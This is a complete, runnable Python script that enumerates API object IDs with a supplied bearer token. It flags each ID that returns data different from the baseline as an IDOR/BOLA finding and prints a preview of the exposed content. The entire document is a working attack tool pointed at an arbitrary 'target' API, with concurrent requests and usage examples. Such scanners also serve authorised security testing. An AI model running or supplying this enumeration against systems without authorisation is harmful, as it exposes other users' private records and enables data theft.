#!/usr/bin/env python3
"""
idor_scanner.py — Automated IDOR/BOLA discovery via differential analysis
Usage: python3 idor_scanner.py https://api.target.com/users/ --token TOKEN --id 1 --max 500
"""

import sys
import json
import urllib.request
import concurrent.futures
import time

def make_request(url, token, method="GET", data=None):
    headers = {"User-Agent": "Mozilla/5.0", "Authorization": f"Bearer {token}"}
    if data:
        headers["Content-Type"] = "application/json"
        req = urllib.request.Request(url, data=json.dumps(data).encode(), headers=headers, method=method)
    else:
        req = urllib.request.Request(url, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status, resp.read(1000).decode("utf-8", errors="ignore")
    except urllib.error.HTTPError as e:
        return e.code, ""
    except Exception:
        return 0, ""

def scan_idor(base_url, token, start_id, max_id):
    """Scan for IDOR by iterating IDs and comparing responses."""
    print(f"[*] Baseline request: {base_url}{start_id}")
    base_status, base_body = make_request(f"{base_url}{start_id}", token)
    print(f"    Status: {base_status}, Length: {len(base_body)}")

    if base_status != 200:
        print("[-] Baseline failed. Check URL and token.")
        return

    findings = []
    batch_size = 20

    for batch_start in range(start_id, min(start_id + max_id, max_id + 1), batch_size):
        batch_end = min(batch_start + batch_size, max_id + 1)
        ids = list(range(batch_start, batch_end))

        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            futures = {executor.submit(make_request, f"{base_url}{i}", token): i for i in ids}
            for future in concurrent.futures.as_completed(futures):
                obj_id = futures[future]
                status, body = future.result()

                if status == 200 and len(body) != len(base_body):
                    findings.append((obj_id, status, len(body), body[:200]))
                    print(f"  [+] IDOR: {base_url}{obj_id} -> {status} ({len(body)} bytes)")
                elif status == 200 and obj_id != start_id:
                    # Same length might still be different data
                    if body != base_body:
                        findings.append((obj_id, status, len(body), body[:200]))
                        print(f"  [+] DIFF: {base_url}{obj_id} -> {status} ({len(body)} bytes)")

        time.sleep(0.5)  # Rate limit

    print(f"\n{'='*60}")
    print(f"IDOR SCAN COMPLETE — {len(findings)} findings")
    print(f"{'='*60}")
    for obj_id, status, length, preview in findings:
        print(f"  /{obj_id} -> {status} | {length}B | {preview[:80]}")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <base_url> --token TOKEN --id START --max MAX")
        print(f"Example: {sys.argv[0]} https://api.target.com/users/ --token eyJ... --id 1 --max 500")
        sys.exit(1)

    base = sys.argv[1]
    token = ""
    start_id = 1
    max_id = 100

    args = sys.argv[2:]
    i = 0
    while i < len(args):
        if args[i] == "--token" and i + 1 < len(args):
            token = args[i + 1]
            i += 2
        elif args[i] == "--id" and i + 1 < len(args):
            start_id = int(args[i + 1])
            i += 2
        elif args[i] == "--max" and i + 1 < len(args):
            max_id = int(args[i + 1])
            i += 2
        else:
            i += 1

    scan_idor(base, token, start_id, max_id)